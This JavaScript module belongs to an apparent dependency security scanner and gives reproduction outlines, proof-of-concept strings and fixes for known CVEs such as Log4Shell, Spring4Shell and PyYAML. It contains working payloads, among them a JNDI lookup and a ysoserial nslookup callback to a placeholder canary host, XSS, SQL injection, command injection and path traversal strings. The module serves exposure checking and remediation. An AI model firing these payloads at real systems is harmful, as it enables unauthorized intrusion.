/* Berkner Tech Security Scanner - CVE reproduction guidance (browser + Node, no DOM/network).
   Produces defensive, verification-focused reproduction outlines for KNOWN, public CVEs so the
   repository owner can confirm exposure on systems they are authorized to test, then remediate.
   Payloads shown are the canonical, publicly documented proof-of-concept strings from the original
   advisories. They are deliberately non-weaponized (canary callbacks, identity commands like `id`). */
(function (g) {
  'use strict';
  const BT = (g.BTScan = g.BTScan || {});

  const RESPONSIBLE_USE = 'Only reproduce this against systems you own or are explicitly authorized to test. ' +
    'These are public, documented proof-of-concept outlines intended to confirm exposure and validate the fix, not to attack third parties.';

  // ---- knowledge base, keyed by CVE id ----
  const KB = {
    'CVE-2021-44228': {
      name: 'Log4Shell (Apache Log4j 2 JNDI lookup)',
      cwe: 'CWE-502',
      prerequisites: ['A vulnerable log4j-core (>=2.0-beta9, <2.15.0; partial in <2.17.1)', 'Any user-controlled value that reaches a logging call'],
      steps: [
        'Stand up a callback listener you control (a Canarytokens.org DNS/HTTP token, or your own LDAP/DNS server in a lab).',
        'Submit the JNDI lookup string in any field the application logs (HTTP User-Agent header, username, search box).',
        'Watch your listener for an inbound DNS or LDAP connection from the target. A callback confirms the lookup fired.',
      ],
      poc: [{ label: 'Test string (placed in a logged input, callback host is yours)', code: '${jndi:ldap://${hostName}.YOUR-CANARY-HOST/a}' }],
      verify: ['Confirm the running log4j-core version on the classpath.', 'A DNS/LDAP hit at your canary host proves the lookup executed.'],
      fixedNote: 'Upgrade log4j-core to 2.17.1 or later. Removing the JndiLookup class or setting log4j2.formatMsgNoLookups=true are stopgaps only.',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2021-44228', 'https://logging.apache.org/log4j/2.x/security.html'],
    },
    'CVE-2022-22965': {
      name: 'Spring4Shell (Spring Framework data-binding RCE)',
      cwe: 'CWE-94',
      prerequisites: ['Spring MVC/WebFlux on JDK 9+', 'Deployed as a traditional WAR on Apache Tomcat', 'spring-beans < 5.3.18 / < 5.2.20'],
      steps: [
        'In a lab copy of the app, send a crafted POST that binds to class.module.classLoader properties through Spring data binding.',
        'The public PoC writes a JSP to the Tomcat web root via the class loader, then requests it.',
        'Treat a written test file (no payload logic) as sufficient proof; do not deploy a functional webshell.',
      ],
      poc: [{ label: 'Malicious binding parameter (concept, from the public advisory)', code: 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=...' }],
      verify: ['Confirm JDK 9+, WAR-on-Tomcat packaging, and the spring-beans version.', 'A test file appearing under the web root confirms exploitability.'],
      fixedNote: 'Upgrade Spring Framework to 5.3.18 / 5.2.20 or later (Spring Boot 2.5.12 / 2.6.6).',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2022-22965', 'https://spring.io/security/cve-2022-22965'],
    },
    'CVE-2015-7501': {
      name: 'Apache Commons Collections unsafe deserialization (InvokerTransformer gadget)',
      cwe: 'CWE-502',
      prerequisites: ['commons-collections 3.x < 3.2.2 (or 4.x < 4.1) on the classpath', 'An endpoint that deserializes attacker-controlled Java objects'],
      steps: [
        'Identify a sink that calls ObjectInputStream.readObject() on untrusted input (RMI, JMX, HTTP body, message queue).',
        'Generate a CommonsCollections gadget payload with the public ysoserial tool in a lab.',
        'Send it to the sink; use a benign command such as `touch /tmp/poc` or a DNS callback as the proof, never a destructive one.',
      ],
      poc: [{ label: 'Generate a benign-command payload (lab only)', code: 'java -jar ysoserial.jar CommonsCollections5 "nslookup YOUR-CANARY-HOST" > payload.bin' }],
      verify: ['Confirm the commons-collections version.', 'Observe the benign command effect (file created, DNS callback) to confirm the gadget chain executed.'],
      fixedNote: 'Upgrade to commons-collections 3.2.2+/4.1+ (unsafe classes disabled by default) and, more importantly, stop deserializing untrusted data or apply an ObjectInputFilter allowlist.',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2015-7501'],
    },
    'CVE-2020-11022': {
      name: 'jQuery cross-site scripting via DOM manipulation of untrusted HTML',
      cwe: 'CWE-79',
      prerequisites: ['jQuery >= 1.2 and < 3.5.0', 'Untrusted HTML passed to a jQuery DOM method (.html(), .append(), etc.)'],
      steps: [
        'Find where the app passes external HTML into a jQuery manipulation method.',
        'Supply markup that jQuery rewrites in a way that executes script.',
        'Load the page and confirm the benign script (an alert) runs.',
      ],
      poc: [{ label: 'Untrusted markup handed to jQuery (browser console, your test page)', code: '$( "#out" ).html( \'<img src=x onerror=alert(document.domain)>\' );' }],
      verify: ['Confirm the jQuery version.', 'The alert firing confirms the sink executes injected markup.'],
      fixedNote: 'Upgrade jQuery to 3.5.0 or later and sanitize HTML with DOMPurify before insertion.',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2020-11022', 'https://blog.jquery.com/2020/04/10/jquery-3-5-0-released/'],
    },
    'CVE-2020-7598': {
      name: 'minimist prototype pollution',
      cwe: 'CWE-1321',
      prerequisites: ['minimist < 1.2.3 (advisory range; upgrade to 1.2.6 to also cover CVE-2021-44906)'],
      steps: [
        'In a Node REPL using the vulnerable version, parse argv containing a __proto__ path.',
        'Read a property off a fresh object to confirm the prototype was polluted.',
      ],
      poc: [{ label: 'Reproduce in a Node REPL (lab only)', code: 'const m = require("minimist");\nm(["--__proto__.polluted", "yes"]);\nconsole.log(({}).polluted); // prints "yes" when vulnerable' }],
      verify: ['({}).polluted returning a value proves global prototype pollution.'],
      fixedNote: 'Upgrade minimist to 1.2.6 or later.',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2020-7598'],
    },
    'CVE-2020-14343': {
      name: 'PyYAML arbitrary code execution via yaml.load',
      cwe: 'CWE-20',
      prerequisites: ['PyYAML < 5.4', 'Use of yaml.load() (or FullLoader) on untrusted input'],
      steps: [
        'In a lab Python shell with the vulnerable version, load a YAML document that uses a Python object constructor tag.',
        'Use a harmless command (id) as the proof.',
      ],
      poc: [{ label: 'Reproduce in a Python shell (lab only)', code: 'import yaml\nyaml.load("!!python/object/apply:os.system [\'id\']", Loader=yaml.FullLoader)' }],
      verify: ['The command output (the id result) appearing confirms code execution.'],
      fixedNote: 'Upgrade to PyYAML 5.4+ and always use yaml.safe_load() for untrusted input.',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2020-14343'],
    },
    'CVE-2022-31129': {
      name: 'moment.js inefficient regular expression (ReDoS)',
      cwe: 'CWE-1333',
      prerequisites: ['moment < 2.29.4', 'A code path that parses externally supplied date strings'],
      steps: [
        'Pass a very long crafted string to moment() in a lab and measure parse time.',
        'Parse time growing super-linearly with input length confirms the ReDoS.',
      ],
      poc: [{ label: 'Measure parse time (lab only)', code: 'const moment = require("moment");\nconst s = "-" + "0".repeat(200000);\nconst t = process.hrtime.bigint(); moment(s); \nconsole.log(Number(process.hrtime.bigint() - t) / 1e6, "ms");' }],
      verify: ['A multi-second parse for a single string indicates the vulnerable regex.'],
      fixedNote: 'Upgrade moment to 2.29.4 or later, and cap the length of user-supplied date strings.',
      refs: ['https://nvd.nist.gov/vuln/detail/CVE-2022-31129'],
    },
  };
  // aliases so older/related ids resolve to the same entry
  const ALIASES = { 'CVE-2021-45046': 'CVE-2021-44228', 'CVE-2020-11023': 'CVE-2020-11022', 'CVE-2021-44906': 'CVE-2020-7598' };

  // ---- CWE-class generic templates (fallback for any other CVE) ----
  function firstCweClass(cwes) {
    const ids = (cwes || []).map(c => String(c).toUpperCase());
    const has = n => ids.indexOf('CWE-' + n) !== -1;
    if (has('502')) return 'deser';
    if (has('1321') || has('1320')) return 'proto';
    if (has('89')) return 'sqli';
    if (has('79') || has('80')) return 'xss';
    if (has('78') || has('77')) return 'cmdi';
    if (has('94') || has('95')) return 'codei';
    if (has('22') || has('23') || has('35')) return 'path';
    if (has('918')) return 'ssrf';
    if (has('611')) return 'xxe';
    if (has('400') || has('1333') || has('1334')) return 'redos';
    if (has('327') || has('326') || has('328')) return 'crypto';
    if (has('287') || has('306') || has('798') || has('862')) return 'authz';
    return 'generic';
  }

  const CWE_TEMPLATES = {
    deser: { label: 'Insecure deserialization', steps: ['Locate where the app deserializes data influenced by an external source (request body, cache, queue, file).', 'In a lab, craft a serialized object for the library and runtime (public gadget tools exist for common stacks).', 'Use a benign side effect (a DNS callback or a created temp file) as proof.'], verify: ['The benign side effect firing confirms object construction from attacker data.'] },
    proto: { label: 'Prototype pollution', steps: ['Find where external keys are merged into objects (config merge, query parsing, deep clone).', 'Supply a payload containing a __proto__ or constructor.prototype path.', 'Read a property off a new, empty object to detect global pollution.'], verify: ['A polluted property visible on a fresh object confirms the issue.'] },
    sqli: { label: 'SQL injection', steps: ['Find a query built from external input without parameter binding.', 'Submit a boolean test (for example appending " OR 1=1 --" to a parameter) against a lab database.', 'Compare responses to confirm the query logic changed.'], verify: ['A differing result set between true and false test conditions confirms injection.'] },
    xss: { label: 'Cross-site scripting', steps: ['Identify reflected or stored input rendered into a page without escaping.', 'Inject a benign marker such as <img src=x onerror=alert(1)>.', 'Load the page and confirm the marker executes.'], verify: ['The benign alert firing confirms script execution in the page context.'] },
    cmdi: { label: 'Command injection', steps: ['Find where input reaches a shell or process call.', 'Append a benign command separator with an identity command (for example "; id").', 'Observe the command output or a timing/DNS side effect.'], verify: ['The injected benign command running confirms the issue.'] },
    codei: { label: 'Code injection / evaluation', steps: ['Find a sink that evaluates input as code or a template.', 'Supply an expression that produces an observable benign result.', 'Confirm the expression was evaluated rather than treated as data.'], verify: ['The evaluated result appearing confirms code execution.'] },
    path: { label: 'Path traversal', steps: ['Find a file operation that takes external path input.', 'Request a traversal sequence toward a known-readable file in a lab (for example ../../etc/hostname).', 'Confirm out-of-scope content is returned.'], verify: ['Receiving a file outside the intended directory confirms traversal.'] },
    ssrf: { label: 'Server-side request forgery', steps: ['Find where the server fetches a URL derived from input.', 'Point it at a callback host you control (or a lab metadata endpoint).', 'Observe the inbound request at your listener.'], verify: ['A callback at your host confirms the server made the request.'] },
    xxe: { label: 'XML external entity injection', steps: ['Find an XML parser that processes untrusted documents.', 'Submit a document declaring an external entity pointing at a callback host you control.', 'Observe the resolution at your listener.'], verify: ['A callback or reflected entity content confirms external-entity resolution.'] },
    redos: { label: 'Regular-expression denial of service', steps: ['Identify the code path that applies the vulnerable pattern to external input.', 'Send a crafted long string and measure processing time in a lab.', 'Confirm super-linear growth with input length.'], verify: ['A single input causing multi-second CPU use confirms the ReDoS.'] },
    crypto: { label: 'Cryptographic weakness', steps: ['Identify where the weak primitive or parameter is used.', 'Demonstrate the weakness with a known test vector or a collision/downgrade in a lab.', 'Document the gap against current guidance (FIPS 140-3, SP 800-131A).'], verify: ['Reproducing the documented weakness confirms exposure.'] },
    authz: { label: 'Authentication / access control', steps: ['Identify the protected action and the missing or weak check.', 'Attempt the action without the expected credential or as a lower-privilege user in a lab.', 'Confirm the action succeeds when it should be denied.'], verify: ['Performing a restricted action without authorization confirms the gap.'] },
    generic: { label: 'General', steps: ['Read the linked advisory for the exact preconditions and affected versions.', 'Recreate the documented trigger in an isolated lab build at the vulnerable version.', 'Use a benign indicator (callback, temp file, timing) as proof.'], verify: ['Confirm the running version is inside the affected range, then observe the documented effect.'] },
  };

  function resolveId(id) {
    if (!id) return null;
    const up = id.toUpperCase();
    return KB[up] ? up : (ALIASES[up] && KB[ALIASES[up]] ? ALIASES[up] : null);
  }

  BT.repro = {
    RESPONSIBLE_USE,
    hasEntry(idOrAliases) {
      const ids = Array.isArray(idOrAliases) ? idOrAliases : [idOrAliases];
      return ids.some(i => resolveId(i));
    },

    // vuln: { id, cve, aliases, cwes, summary, fixed }; dep: { name, version, ecosystem }
    forVuln(vuln, dep) {
      vuln = vuln || {};
      const candidates = [vuln.cve, vuln.id].concat(vuln.aliases || []).filter(Boolean);
      let known = null;
      for (const c of candidates) { const r = resolveId(c); if (r) { known = KB[r]; break; } }
      const pkg = dep ? (dep.name + (dep.version ? ' ' + dep.version : '')) : (vuln.pkg || 'the dependency');
      const fixed = vuln.fixed;

      if (known) {
        return {
          kind: 'known',
          title: known.name,
          prerequisites: known.prerequisites,
          steps: known.steps,
          poc: known.poc || [],
          verify: known.verify || [],
          remediation: known.fixedNote || (fixed ? 'Upgrade to ' + fixed + ' or later.' : 'Upgrade to a patched release.'),
          references: (known.refs || []).concat(vuln.references || []).filter(dedupe()),
          responsibleUse: RESPONSIBLE_USE,
        };
      }

      const cls = firstCweClass(vuln.cwes);
      const t = CWE_TEMPLATES[cls];
      const cweLabel = t.label;
      return {
        kind: 'generic',
        title: cweLabel + ' (' + (vuln.cve || vuln.id || 'advisory') + ')',
        prerequisites: [pkg + ' at the affected version on a reachable code path'],
        steps: t.steps,
        poc: [],
        verify: t.verify,
        remediation: fixed ? 'Upgrade ' + pkg + ' to ' + fixed + ' or later.' : 'Upgrade ' + pkg + ' to the latest patched release; review the advisory for interim mitigations.',
        references: (vuln.references && vuln.references.length ? vuln.references : ['https://osv.dev/vulnerability/' + (vuln.id || '')]).filter(Boolean),
        responsibleUse: RESPONSIBLE_USE,
      };
    },

    // pull CVE ids out of offline supply-chain findings (title + compliance strings) for the CVE list
    extractFromFindings(findings) {
      const out = [];
      const seen = {};
      const re = /CVE-\d{4}-\d{3,7}/g;
      for (const f of findings || []) {
        if (f.category !== 'supply-chain') continue;
        const hay = (f.title || '') + ' ' + (f.compliance || []).join(' ') + ' ' + (f.excerpt || '');
        let m;
        while ((m = re.exec(hay))) {
          const cve = m[0].toUpperCase();
          if (seen[cve]) continue;
          seen[cve] = true;
          const pkgMatch = (f.title || '').match(/^([A-Za-z0-9_.@/-]+)/);
          out.push({ cve, id: cve, severity: f.severity, summary: f.title, pkg: pkgMatch ? pkgMatch[1] : null, file: f.file, source: 'offline' });
        }
      }
      return out;
    },
  };

  function dedupe() { const s = {}; return v => (s[v] ? false : (s[v] = true)); }
})(globalThis);
